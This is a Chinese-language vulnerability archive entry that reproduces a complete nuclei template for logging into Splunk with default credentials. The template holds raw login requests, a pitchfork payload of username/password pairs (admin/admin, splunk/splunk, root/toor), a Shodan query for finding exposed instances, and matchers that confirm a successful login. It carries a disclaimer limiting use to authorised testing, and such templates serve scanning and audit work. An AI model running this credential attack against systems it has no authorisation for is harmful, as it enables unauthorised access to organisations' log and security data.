---
title: 'splunk-default-login: Splunk - Default Password'
cve: ''
severity: 高危
type: ''
vendor: splunk
product: Splunk
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/splunk/splunk-default-login.yaml
biupoc_url: https://poc.biu.life/ti/LgSehLuHrUETJpbbrB4pWCodpln3-fsHZR_b_ghIIdvjycaYfEfLFOHJfpwgbl9AU14x2hfJAz95vEg-uvgw
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/splunk/splunk-default-login.yaml
- https://community.splunk.com/t5/Security/What-is-new-Splunk-admin-password/m-p/502916
- https://community.splunk.com/t5/Security/Splunk-Admin-Password/m-p/326020
- https://docs.splunk.com/Documentation/Splunk/9.3.2/Installation/StartSplunkforthefirsttime
- https://hurricanelabs.com/splunk-tutorials/splunk-7-1-performing-a-splunk-password-reset/
- https://community.splunk.com/t5/Dashboards-Visualizations/Default-Credentials-on-Splunk-Trial-License/m-p/491917
- https://docs.splunk.com/Documentation/VMW/4.0.4/User/Loginandgetstarted
- https://www.192-168-1-1-ip.co/router/splunk/splunk/17960/
- https://stackoverflow.com/questions/65565490/what-is-the-default-password-of-splunk-enterprises
- https://help.splunk.com/en/splunk-cloud-platform/administer/manage-users-and-security/10.3.2512/manage-credentials-and-keys/configure-splunk-password-policies
---

# splunk-default-login: Splunk - Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LgSehLuHrUETJpbbrB4pWCodpln3-fsHZR_b_ghIIdvjycaYfEfLFOHJfpwgbl9AU14x2hfJAz95vEg-uvgw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Splunk
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Splunk Default Password Vulnerability exposes systems to unauthorized access, compromising data integrity and security.

## PoC

```yaml
id: splunk-default-login

info:
  name: Splunk - Default Password
  author: pussycat0x
  severity: high
  description: |
    Splunk Default Password Vulnerability exposes systems to unauthorized access, compromising data integrity and security.
  classification:
    cpe: cpe:2.3:a:splunk:splunk:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 9
    vendor: splunk
    product: splunk
    shodan-query: http.title:"Splunk"
  tags: default-login,splunk,vuln

http:
  - raw:
      - |
        GET /en-US/account/login?return_to=%2Fen-US%2Faccount%2F HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /en-US/account/login HTTP/1.1
        Host: {{Hostname}}
        Accept-Encoding: gzip, deflate, br
        Referer: {{BaseURL}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
        X-Requested-With: XMLHttpRequest
        Origin: {{BaseURL}}

        {{cval}}&username={{username}}&password={{password}}&return_to=%2Fen-US%2F&set_has_logged_in=false
      - |
        GET /en-US/splunkd/__raw/services/server/health/splunkd?output_mode=json&_= HTTP/1.1
        Host: {{Hostname}}
        Accept-Encoding: gzip, deflate, br
        Referer: {{BaseURL}}

    attack: pitchfork
    payloads:
      username:
        - "admin"
        - "splunk"
        - "root"
      password:
        - "admin"
        - "splunk"
        - "toor"
    stop-at-first-match: true
    host-redirects: true

    matchers-condition: and
    matchers:
      - type: word
        part: body_3
        words:
          - "splunkd"
          - "updated"
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        internal: true
        name: cval
        part: header
        regex:
          - 'cval=([0-9]+)'
# digest: 4a0a00473045022100ba6be1bcf2a4465b83e15205d96de4d286f4dfafa6b878fb276a06eb16c267f202203f7c6c721e200fe7943a7077106c5f72d7f72496ff4c77e24cafa5fba5831146:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_splunk-default-login-splunk-default-password.yaml`](../../pocs/2025/2025_splunk-default-login-splunk-default-password.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/splunk/splunk-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/splunk/splunk-default-login.yaml
- https://community.splunk.com/t5/Security/What-is-new-Splunk-admin-password/m-p/502916
- https://community.splunk.com/t5/Security/Splunk-Admin-Password/m-p/326020
- https://docs.splunk.com/Documentation/Splunk/9.3.2/Installation/StartSplunkforthefirsttime
- https://hurricanelabs.com/splunk-tutorials/splunk-7-1-performing-a-splunk-password-reset/
- https://community.splunk.com/t5/Dashboards-Visualizations/Default-Credentials-on-Splunk-Trial-License/m-p/491917
- https://docs.splunk.com/Documentation/VMW/4.0.4/User/Loginandgetstarted
- https://www.192-168-1-1-ip.co/router/splunk/splunk/17960/
- https://stackoverflow.com/questions/65565490/what-is-the-default-password-of-splunk-enterprises
- https://help.splunk.com/en/splunk-cloud-platform/administer/manage-users-and-security/10.3.2512/manage-credentials-and-keys/configure-splunk-password-policies
